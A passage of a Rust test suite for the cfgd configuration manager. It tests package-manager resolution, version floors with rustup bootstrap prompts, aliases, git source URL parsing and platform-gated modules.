        .offering("cargo", "1.75")
        .reporting_version("1.80")
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "cargo".into(),
        min_version: Some("1.85".into()),
        prefer: vec!["cargo".into()],
        aliases: [("apt".to_string(), "rust-cargo".to_string())].into(),
        ..Default::default()
    };
    let held = match resolve_package(&entry, "nvim", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::HeldByManager(held))) => held,
        other => panic!("a held manager below its floor is reported: {other:?}"),
    };
    assert!(!held.judgment.met());
    assert_eq!(
        held.aliases,
        ["rust-cargo"],
        "what another manager lists it as"
    );
    assert_eq!(
        held.clause(managers.get("cargo").copied()),
        "cargo 1.80 is on this host, below the declared minVersion 1.85; \
         raise it with cargo's own upgrade",
        "the clause says what the host actually holds and what raises it"
    );
}

/// A held manager nothing on this host can raise is still reported, and the
/// clause says the raise is the reader's to perform: pointing at a verb no
/// manager declares would name a command that does not exist.
#[test]
fn a_held_manager_with_no_raise_verb_says_the_raise_is_by_hand() {
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .offering("cargo", "1.75")
        .reporting_version("1.80")
        .without_upgrade_verb();
    let managers = make_manager_map(&[("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "cargo".into(),
        min_version: Some("1.85".into()),
        prefer: vec!["cargo".into()],
        ..Default::default()
    };
    let held = match resolve_package(&entry, "nvim", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::HeldByManager(held))) => held,
        other => panic!("a held manager below its floor is reported: {other:?}"),
    };
    assert_eq!(
        held.clause(managers.get("cargo").copied()),
        "cargo 1.80 is on this host, below the declared minVersion 1.85; \
         nothing cfgd can run raises cargo, so it must be raised by hand"
    );
}

/// The converged machine: the run provisioned cargo through rustup, so every
/// listing still offers 1.75 while the binary on the host reports 1.90. The
/// manager the entry names IS the delivery, so the declaration is satisfied
/// where the listings alone would refuse it on every run after the first.
#[test]
fn a_floor_the_manager_this_host_already_holds_meets_resolves_as_held() {
    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .reporting_version("1.90")
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "cargo".into(),
        min_version: Some("1.85".into()),
        prefer: vec!["apt".into()],
        ..Default::default()
    };

    let held = match resolve_package(&entry, "rust", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::HeldByManager(held))) => held,
        other => panic!("the manager on this host answers the floor: {other:?}"),
    };
    assert_eq!(held.package, "cargo");
    assert_eq!(held.module, "rust");
    assert_eq!(
        held.judgment,
        crate::modules::FloorJudgment::Met {
            version: "1.90".into()
        },
        "the version is what the manager's own binary reports"
    );
    assert_eq!(held.floor, "1.85");
}

/// A manager whose binary states no version has answered nothing, so the
/// verdict says so and claims no shortfall it never measured, and the
/// clause names what a reader would look at to make the version readable.
#[test]
fn a_floor_a_held_manager_states_no_version_for_resolves_as_unproven() {
    let cargo = crate::test_helpers::MockPackageManager::new("cargo").offering("cargo", "1.75");
    let managers = make_manager_map(&[("cargo", &cargo)]);
    let entry = ModulePackageEntry {
        name: "cargo".into(),
        min_version: Some("1.85".into()),
        prefer: vec!["cargo".into()],
        ..Default::default()
    };
    let held = match resolve_package(&entry, "nvim", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::HeldByManager(held))) => held,
        other => panic!("a floor nothing could judge is reported: {other:?}"),
    };
    assert!(!held.judgment.met());
    assert_eq!(
        held.clause(managers.get("cargo").copied()),
        "cannot judge cargo against the declared minVersion 1.85: it reports no version; \
         check that cargo is on this process's PATH",
        "a version nothing could read is a question that was never answered"
    );
}

/// The held version is judged in the MANAGER's own grammar. A winget-family
/// fourth component is a version semver refuses outright, so the shared
/// comparer would call a converged machine short of its floor.
#[test]
fn a_held_managers_floor_is_judged_in_its_own_version_grammar() {
    let held_version = "133.0.6943.98";
    assert!(
        !crate::version_meets_floor(held_version, "133"),
        "the premise: the shared comparer cannot read a fourth component, so \
         the two answers really do disagree"
    );
    let apt = MockManager::new("apt").with_package("choco", "1.0");
    let choco = crate::test_helpers::MockPackageManager::new("choco")
        .reading_its_own_version_grammar()
        .reporting_version(held_version);
    let managers = make_manager_map(&[("apt", &apt), ("choco", &choco)]);
    let entry = ModulePackageEntry {
        name: "choco".into(),
        min_version: Some("133".into()),
        prefer: vec!["apt".into()],
        ..Default::default()
    };

    let held = match resolve_package(&entry, "win", &linux_ubuntu_platform(), &managers, None) {
        Ok(Some(PackageResolution::HeldByManager(held))) => held,
        other => panic!("the manager's own grammar clears the floor: {other:?}"),
    };
    assert_eq!(
        held.judgment,
        crate::modules::FloorJudgment::Met {
            version: held_version.into()
        }
    );
    assert_eq!(held.floor, "133");
}

/// The policy every verb that installs nothing hands the resolver refuses the
/// route, and the refusal names it: the reader is told what would have met the
/// floor and how to let a later run take it.
#[test]
fn the_refusing_policy_names_the_route_it_would_not_take() {
    let dir = tempfile::tempdir().unwrap();
    let module_dir = dir.path().join("modules").join("rust");
    std::fs::create_dir_all(&module_dir).unwrap();
    std::fs::write(
        module_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: rust
spec:
  packages:
    - name: cargo
      minVersion: "1.85"
      prefer: [apt]
"#,
    )
    .unwrap();

    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["rust".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap_err()
    .to_string();
    assert_eq!(
        err,
        "package 'cargo' in module 'rust' cannot be resolved: apt offers cargo 1.75, below \
         the declared minVersion 1.85; cargo can be provisioned via rustup: re-run with --yes, \
         or on a terminal"
    );
}

/// Write one module body under `root/modules/<name>`, for a resolution fixture
/// whose subject is which package a refusal names.
fn write_module_packages(root: &std::path::Path, name: &str, packages: &str) {
    let module_dir = root.join("modules").join(name);
    std::fs::create_dir_all(&module_dir).unwrap();
    std::fs::write(
        module_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec:\n  packages:\n{packages}"
        ),
    )
    .unwrap();
}

/// A routeable floor and a hard refusal in one module: the package nothing can
/// answer is the one the run names, because a reader asked to approve a
/// toolchain install for a configuration that cannot resolve anyway is being
/// asked the wrong question.
#[test]
fn a_refusal_outranks_a_route_within_one_module() {
    let dir = tempfile::tempdir().unwrap();
    write_module_packages(
        dir.path(),
        "rust",
        concat!(
            "    - name: cargo\n      minVersion: \"1.85\"\n      prefer: [apt]\n",
            "    - name: neovim\n      minVersion: \"0.9\"\n      prefer: [apt]\n",
        ),
    );

    let apt = MockManager::new("apt")
        .with_package("cargo", "1.75")
        .with_package("neovim", "0.6.1");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["rust".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap_err()
    .to_string();
    assert_eq!(
        err,
        "package 'neovim' in module 'rust' cannot be resolved: every available manager offers \
         a version below the declared minVersion 0.9"
    );
}

/// A run can deliver one copy of a manager, so two modules flooring one package
/// are one question: asked once, at the strictest of the two floors, naming
/// both modules the answer rides on.
#[test]
fn a_run_asks_one_question_per_package_at_the_strictest_floor() {
    let dir = tempfile::tempdir().unwrap();
    write_module_packages(
        dir.path(),
        "rust",
        "    - name: cargo\n      minVersion: \"1.80\"\n      prefer: [apt]\n",
    );
    write_module_packages(
        dir.path(),
        "tools",
        "    - name: cargo\n      minVersion: \"1.85\"\n      prefer: [apt]\n",
    );

    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let asked = std::sync::Mutex::new(Vec::<FloorBootstrap>::new());
    let resolved = resolve_modules(
        &["rust".into(), "tools".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &|route| {
            asked.lock().unwrap().push(route.clone());
            Ok(FloorAnswer::Yes)
        },
    )
    .unwrap();

    let asked = asked.into_inner().unwrap();
    assert_eq!(asked.len(), 1, "one question per package: {asked:?}");
    assert_eq!(
        asked[0].floor, "1.85",
        "the strictest floor is the one asked"
    );
    assert_eq!(
        asked[0].asking_modules().collect::<Vec<_>>(),
        vec!["rust", "tools"],
        "the reader is owed every module the answer rides on"
    );
    assert_eq!(
        asked[0].asking_clause(),
        "apt offers cargo 1.75, below the declared minVersion 1.85 that modules \'rust\', \'tools\' ask for"
    );
    let routed: Vec<&str> = resolved
        .iter()
        .filter(|m| !m.floor_bootstraps.is_empty())
        .map(|m| m.name.as_str())
        .collect();
    assert_eq!(
        routed,
        vec!["rust", "tools"],
        "one yes answers for every module that asked"
    );
}

/// The offer the one question quotes is the one belonging to the floor that
/// won it.
///
/// Two modules naming one package price it against their own `prefer` lists,
/// so each route carries the best proven-below offer ITS candidates made. A
/// question pairing `tools`' floor with `rust`' offer would state a shortfall
/// neither module declared: apt never offered anything against 1.85.
#[test]
fn the_folded_question_quotes_the_offer_of_the_floor_that_won() {
    let dir = tempfile::tempdir().unwrap();
    write_module_packages(
        dir.path(),
        "rust",
        "    - name: cargo\n      minVersion: \"1.80\"\n      prefer: [apt]\n",
    );
    write_module_packages(
        dir.path(),
        "tools",
        "    - name: cargo\n      minVersion: \"1.85\"\n      prefer: [snap]\n",
    );

    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    let snap = MockManager::new("snap").with_package("cargo", "1.78");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("snap", &snap), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let asked = std::sync::Mutex::new(Vec::<FloorBootstrap>::new());
    resolve_modules(
        &["rust".into(), "tools".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &|route| {
            asked.lock().unwrap().push(route.clone());
            Ok(FloorAnswer::Yes)
        },
    )
    .unwrap();

    let asked = asked.into_inner().unwrap();
    assert_eq!(asked.len(), 1, "one question per package: {asked:?}");
    assert_eq!(
        asked[0].offer_clause(),
        "snap offers cargo 1.78, below the declared minVersion 1.85",
        "the offer moved with the floor it falls short of"
    );
}

/// The two refusals are not one refusal: a reader who answered no has already
/// been asked, so nothing tells them to re-run on a terminal.
#[test]
fn a_declined_route_reads_differently_from_one_nobody_could_be_asked_about() {
    let dir = tempfile::tempdir().unwrap();
    write_module_packages(
        dir.path(),
        "rust",
        "    - name: cargo\n      minVersion: \"1.85\"\n      prefer: [apt]\n",
    );

    let apt = MockManager::new("apt").with_package("cargo", "1.75");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let refusal = |answer: FloorAnswer| {
        resolve_modules(
            &["rust".into()],
            dir.path(),
            cache_dir.path(),
            &[],
            &linux_ubuntu_platform(),
            &managers,
            None,
            &printer,
            &|_| Ok(answer),
        )
        .unwrap_err()
        .to_string()
    };

    assert_eq!(
        refusal(FloorAnswer::Declined),
        "package \'cargo\' in module \'rust\' cannot be resolved: apt offers cargo 1.75, below \
         the declared minVersion 1.85; the rustup provision of cargo was declined"
    );
    assert_eq!(
        refusal(FloorAnswer::NobodyToAsk),
        "package \'cargo\' in module \'rust\' cannot be resolved: apt offers cargo 1.75, below \
         the declared minVersion 1.85; cargo can be provisioned via rustup: re-run with --yes, \
         or on a terminal"
    );
}

/// The same order across modules: a route in the first module does not end the
/// walk, so a later module's hard refusal is what the run reports.
#[test]
fn a_refusal_in_a_later_module_outranks_an_earlier_modules_route() {
    let dir = tempfile::tempdir().unwrap();
    write_module_packages(
        dir.path(),
        "rust",
        "    - name: cargo\n      minVersion: \"1.85\"\n      prefer: [apt]\n",
    );
    write_module_packages(
        dir.path(),
        "tools",
        "    - name: neovim\n      minVersion: \"0.9\"\n      prefer: [apt]\n",
    );

    let apt = MockManager::new("apt")
        .with_package("cargo", "1.75")
        .with_package("neovim", "0.6.1");
    let cargo = crate::test_helpers::MockPackageManager::new("cargo")
        .unavailable()
        .bootstrappable_via("rustup");
    let managers = make_manager_map(&[("apt", &apt), ("cargo", &cargo)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["rust".into(), "tools".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap_err()
    .to_string();
    assert_eq!(
        err,
        "package 'neovim' in module 'tools' cannot be resolved: every available manager offers \
         a version below the declared minVersion 0.9"
    );
}

/// One clause for one offer: every surface naming a route reads this, so the
/// confirmation, the plan row and `cfgd doctor` cannot word it three ways.
#[test]
fn a_routes_offer_clause_names_the_manager_the_package_and_both_versions() {
    let route = FloorBootstrap {
        aliases: Vec::new(),
        package: "cargo".into(),
        module: "rust".into(),
        found_in: "apt".into(),
        found: "1.75".into(),
        floor: "1.85".into(),
        via: "rustup".into(),
        also_declared_by: Vec::new(),
    };
    assert_eq!(
        route.offer_clause(),
        "apt offers cargo 1.75, below the declared minVersion 1.85"
    );
}

#[test]
fn resolve_package_alias_applied() {
    let apt = MockManager::new("apt").with_package("fd-find", "8.7.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "fd".into(),
        min_version: None,
        prefer: vec![],
        aliases: [("apt".to_string(), "fd-find".to_string())]
            .into_iter()
            .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "test", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.canonical_name, "fd");
    assert_eq!(result.resolved_name, "fd-find");
    assert_eq!(result.manager, "apt");
}

/// Who chose the manager, recorded where the declaration is in scope.
///
/// A `prefer` list makes every candidate the author's own, an `aliases` key
/// names one manager specifically, and an entry carrying neither lands on
/// cfgd's platform default — a choice this crate made, which
/// `declared_manager_routes` must not read as a statement by the module.
#[test]
fn resolve_package_records_whether_the_author_named_the_manager() {
    let apt = MockManager::new("apt")
        .with_package("fd-find", "8.7.0")
        .with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("apt", &apt)]);
    let platform = linux_ubuntu_platform();

    let resolve = |entry: ModulePackageEntry| {
        resolve_package(&entry, "test", &platform, &managers, None)
            .unwrap()
            .map(package_of)
            .unwrap()
    };

    let defaulted = resolve(ModulePackageEntry {
        name: "ripgrep".into(),
        ..Default::default()
    });
    assert_eq!(defaulted.manager, "apt");
    assert!(
        !defaulted.manager_declared,
        "apt is this platform's native manager, not something the module said"
    );

    let preferred = resolve(ModulePackageEntry {
        name: "ripgrep".into(),
        prefer: vec!["apt".into()],
        ..Default::default()
    });
    assert!(
        preferred.manager_declared,
        "every candidate of a `prefer` list is one the author wrote"
    );

    let aliased = resolve(ModulePackageEntry {
        name: "fd".into(),
        aliases: [("apt".to_string(), "fd-find".to_string())]
            .into_iter()
            .collect(),
        ..Default::default()
    });
    assert_eq!(aliased.resolved_name, "fd-find");
    assert!(
        aliased.manager_declared,
        "an `aliases` key names the manager it is keyed on"
    );
}

#[test]
fn resolve_package_alias_winget() {
    let winget = MockManager::new("winget").with_package("Microsoft.VisualStudioCode", "1.85.0");
    let managers = make_manager_map(&[("winget", &winget)]);
    let platform = linux_ubuntu_platform(); // platform doesn't matter for prefer-based resolution

    let entry = ModulePackageEntry {
        name: "vscode".to_string(),
        min_version: None,
        prefer: vec!["winget".to_string()],
        aliases: [(
            "winget".to_string(),
            "Microsoft.VisualStudioCode".to_string(),
        )]
        .into_iter()
        .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "editor", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.canonical_name, "vscode");
    assert_eq!(result.resolved_name, "Microsoft.VisualStudioCode");
    assert_eq!(result.manager, "winget");
}

#[test]
fn resolve_package_alias_chocolatey() {
    let choco = MockManager::new("chocolatey").with_package("nodejs.install", "21.4.0");
    let managers = make_manager_map(&[("chocolatey", &choco)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "node".to_string(),
        min_version: None,
        prefer: vec!["chocolatey".to_string()],
        aliases: [("chocolatey".to_string(), "nodejs.install".to_string())]
            .into_iter()
            .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "runtime", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.canonical_name, "node");
    assert_eq!(result.resolved_name, "nodejs.install");
    assert_eq!(result.manager, "chocolatey");
}

#[test]
fn resolve_package_alias_scoop() {
    let scoop = MockManager::new("scoop").with_package("rg", "14.1.0");
    let managers = make_manager_map(&[("scoop", &scoop)]);
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".to_string(),
        min_version: None,
        prefer: vec!["scoop".to_string()],
        aliases: [("scoop".to_string(), "rg".to_string())]
            .into_iter()
            .collect(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    let result = resolve_package(&entry, "tools", &platform, &managers, None)
        .unwrap()
        .map(package_of)
        .unwrap();
    assert_eq!(result.canonical_name, "ripgrep");
    assert_eq!(result.resolved_name, "rg");
    assert_eq!(result.manager, "scoop");
}

#[test]
fn resolve_package_manager_not_registered() {
    let managers: HashMap<String, &dyn PackageManager> = HashMap::new();
    let platform = linux_ubuntu_platform();

    let entry = ModulePackageEntry {
        name: "ripgrep".into(),
        min_version: None,
        prefer: vec!["brew".into()],
        aliases: HashMap::new(),
        script: None,
        deny: vec![],
        platforms: vec![],
        ..Default::default()
    };

    // brew not in managers map → unresolvable
    let result = resolve_package(&entry, "test", &platform, &managers, None);
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("ripgrep"),
        "error should mention the package name: {err}"
    );
    assert!(
        err.contains("cannot be resolved"),
        "error should indicate unresolvable: {err}"
    );
    assert!(
        err.contains("no manager for it is available on this host"),
        "nothing was asked about a floor here: {err}"
    );
}

// --- Git URL parsing tests ---

#[test]
fn parse_git_source_plain_https() {
    let src = parse_git_source("https://github.com/user/repo.git").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.tag, None);
    assert_eq!(src.git_ref, None);
    assert_eq!(src.subdir, None);
}

#[test]
fn parse_git_source_with_tag() {
    let src = parse_git_source("https://github.com/user/repo.git@v2.1.0").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.tag, Some("v2.1.0".into()));
    assert_eq!(src.git_ref, None);
    assert_eq!(src.subdir, None);
}

#[test]
fn parse_git_source_with_ref() {
    let src = parse_git_source("https://github.com/user/repo.git?ref=dev").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.tag, None);
    assert_eq!(src.git_ref, Some("dev".into()));
    assert_eq!(src.subdir, None);
}

#[test]
fn parse_git_source_with_subdir() {
    let src = parse_git_source("https://github.com/user/repo.git//nvim").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/repo.git");
    assert_eq!(src.tag, None);
    assert_eq!(src.git_ref, None);
    assert_eq!(src.subdir, Some("nvim".into()));
}

#[test]
fn parse_git_source_subdir_with_tag() {
    let src = parse_git_source("https://github.com/user/dotfiles.git//nvim@v3.0").unwrap();
    assert_eq!(src.repo_url, "https://github.com/user/dotfiles.git");
    assert_eq!(src.tag, Some("v3.0".into()));
    assert_eq!(src.subdir, Some("nvim".into()));
}

#[test]
fn parse_git_source_ssh_with_tag() {
    let src = parse_git_source("git@github.com:user/nvim-config.git@v2.1.0").unwrap();
    assert_eq!(src.repo_url, "git@github.com:user/nvim-config.git");
    assert_eq!(src.tag, Some("v2.1.0".into()));
}

#[test]
fn parse_git_source_ssh_with_ref() {
    let src = parse_git_source("git@github.com:user/nvim-config.git?ref=main").unwrap();
    assert_eq!(src.repo_url, "git@github.com:user/nvim-config.git");
    assert_eq!(src.git_ref, Some("main".into()));
    assert_eq!(src.tag, None);
}

#[test]
fn parse_git_source_not_git_url() {
    let result = parse_git_source("config/");
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("not a git URL"),
        "error should say 'not a git URL': {err}"
    );
    assert!(
        err.contains("config/"),
        "error should include the invalid input: {err}"
    );
}

#[test]
fn is_git_source_tests() {
    assert!(is_git_source("https://github.com/user/repo.git"));
    assert!(is_git_source("git@github.com:user/repo.git"));
    assert!(is_git_source("ssh://git@github.com/user/repo.git"));
    assert!(!is_git_source("config/"));
    assert!(!is_git_source("../relative/path"));
    assert!(!is_git_source("~/.config/nvim"));
}

// --- Git cache dir tests ---

#[test]
fn git_cache_dir_deterministic() {
    let base = Path::new("/tmp/cache");
    let dir1 = git_cache_dir(base, "https://github.com/user/repo.git");
    let dir2 = git_cache_dir(base, "https://github.com/user/repo.git");
    assert_eq!(dir1, dir2);
}

#[test]
fn git_cache_dir_different_urls() {
    let base = Path::new("/tmp/cache");
    let dir1 = git_cache_dir(base, "https://github.com/user/repo1.git");
    let dir2 = git_cache_dir(base, "https://github.com/user/repo2.git");
    assert_ne!(dir1, dir2);
}

// --- File resolution tests ---

#[test]
fn resolve_local_files() {
    let dir = tempfile::tempdir().unwrap();
    let config_dir = dir.path().join("config");
    std::fs::create_dir_all(&config_dir).unwrap();
    std::fs::write(config_dir.join("init.lua"), "-- test").unwrap();

    let module = LoadedModule {
        version: None,
        name: "nvim".into(),
        spec: ModuleSpec {
            files: vec![ModuleFileEntry {
                patch: None,
                source: "config/".into(),
                target: "/home/user/.config/nvim/".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        },
        dir: dir.path().to_path_buf(),
        origin: None,
    };

    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();
    let resolved = resolve_module_files(&module, cache_dir.path(), &printer).unwrap();
    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].source, dir.path().join("config/"));
    assert_eq!(
        resolved[0].target,
        PathBuf::from("/home/user/.config/nvim/")
    );
    assert!(!resolved[0].is_git_source);
}

// --- Full resolution test with filesystem ---

#[test]
fn full_module_resolution() {
    let dir = tempfile::tempdir().unwrap();

    // Create two modules: node (leaf) and nvim (depends on node)
    let node_dir = dir.path().join("modules").join("node");
    std::fs::create_dir_all(&node_dir).unwrap();
    std::fs::write(
        node_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: node
spec:
  packages:
    - name: nodejs
      aliases:
        brew: node
"#,
    )
    .unwrap();

    let nvim_dir = dir.path().join("modules").join("nvim");
    std::fs::create_dir_all(&nvim_dir).unwrap();
    std::fs::write(
        nvim_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: nvim
spec:
  depends: [node]
  packages:
    - name: neovim
    - name: ripgrep
  scripts:
    postApply:
      - nvim --headless "+Lazy! sync" +qa
"#,
    )
    .unwrap();

    let brew = MockManager::new("brew")
        .with_package("node", "20.0.0")
        .with_package("neovim", "0.10.2")
        .with_package("ripgrep", "14.1.0");

    let managers = make_manager_map(&[("brew", &brew)]);
    let platform = macos_platform();

    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let resolved = resolve_modules(
        &["nvim".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &platform,
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();

    // node should come before nvim
    assert_eq!(resolved.len(), 2);
    assert_eq!(resolved[0].name, "node");
    assert_eq!(resolved[1].name, "nvim");

    // node packages
    assert_eq!(resolved[0].packages.len(), 1);
    assert_eq!(resolved[0].packages[0].canonical_name, "nodejs");
    assert_eq!(resolved[0].packages[0].resolved_name, "node"); // alias
    assert_eq!(resolved[0].packages[0].manager, "brew");

    // nvim packages
    assert_eq!(resolved[1].packages.len(), 2);
    assert_eq!(resolved[1].packages[0].canonical_name, "neovim");
    assert_eq!(resolved[1].packages[1].canonical_name, "ripgrep");

    // nvim scripts
    assert_eq!(resolved[1].post_apply_scripts.len(), 1);
}

#[test]
fn resolve_modules_populates_on_drift_scripts() {
    let dir = tempfile::tempdir().unwrap();

    let mod_dir = dir.path().join("modules").join("watched");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: watched
spec:
  scripts:
    onDrift:
      - echo drifted
"#,
    )
    .unwrap();

    let managers = make_manager_map(&[]);
    let platform = linux_ubuntu_platform();
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let resolved = resolve_modules(
        &["watched".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &platform,
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();

    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].on_drift_scripts.len(), 1);
    assert_eq!(
        resolved[0].on_drift_scripts[0].run_str(),
        "echo drifted",
        "module onDrift scripts must survive resolution"
    );
}

#[test]
fn skipped_resolved_module_has_empty_on_drift_scripts() {
    let skipped = ResolvedModule::skipped(
        "gated".into(),
        std::path::PathBuf::from("/tmp/gated"),
        Vec::new(),
        false,
        "platform not matched".into(),
        None,
    );
    assert!(
        skipped.on_drift_scripts.is_empty(),
        "a platform-skipped module must carry no onDrift scripts"
    );
}

#[test]
fn resolve_modules_platform_gated_module_is_skipped_not_dropped() {
    let dir = tempfile::tempdir().unwrap();

    let mac_only_dir = dir.path().join("modules").join("macstuff");
    std::fs::create_dir_all(&mac_only_dir).unwrap();
    std::fs::write(
        mac_only_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: macstuff
spec:
  platforms: [macos]
  packages:
    - name: rectangle
  files:
    - source: nonexistent.conf
      target: ~/.macstuff
"#,
    )
    .unwrap();

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    // On Linux the macOS-only module is gated out — it must still appear,
    // carrying the skip reason and empty packages/files (no resolution ran,
    // so the missing file source did not error).
    let resolved = resolve_modules(
        &["macstuff".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();
    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].name, "macstuff");
    assert!(resolved[0].packages.is_empty());
    assert!(resolved[0].files.is_empty());
    let reason = resolved[0]
        .platform_skip_reason
        .as_deref()
        .expect("platform-gated module must carry a skip reason");
    assert!(
        reason.contains("macos"),
        "skip reason should name the required platform: {reason}"
    );

    // On macOS the same module is active — no skip reason, and its package
    // resolves through the native manager.
    let brew = MockManager::new("brew").with_package("rectangle", "0.9.0");
    let mac_managers = make_manager_map(&[("brew", &brew)]);
    let resolved = resolve_modules(
        &["macstuff".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &macos_platform(),
        &mac_managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();
    assert_eq!(resolved.len(), 1);
    assert!(resolved[0].platform_skip_reason.is_none());
    assert_eq!(resolved[0].packages.len(), 1);
}

#[test]
fn resolve_modules_active_dependent_on_skipped_module_is_config_error() {
    let dir = tempfile::tempdir().unwrap();

    let dep_dir = dir.path().join("modules").join("macbase");
    std::fs::create_dir_all(&dep_dir).unwrap();
    std::fs::write(
        dep_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: macbase
spec:
  platforms: [macos]
"#,
    )
    .unwrap();

    let user_dir = dir.path().join("modules").join("app");
    std::fs::create_dir_all(&user_dir).unwrap();
    std::fs::write(
        user_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: app
spec:
  depends: [macbase]
"#,
    )
    .unwrap();

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["app".into()],
        dir.path(),
        cache_dir.path(),
        &[],
        &linux_ubuntu_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .expect_err("active module depending on a skipped module must be a config error");
    let msg = format!("{err}");
    assert!(
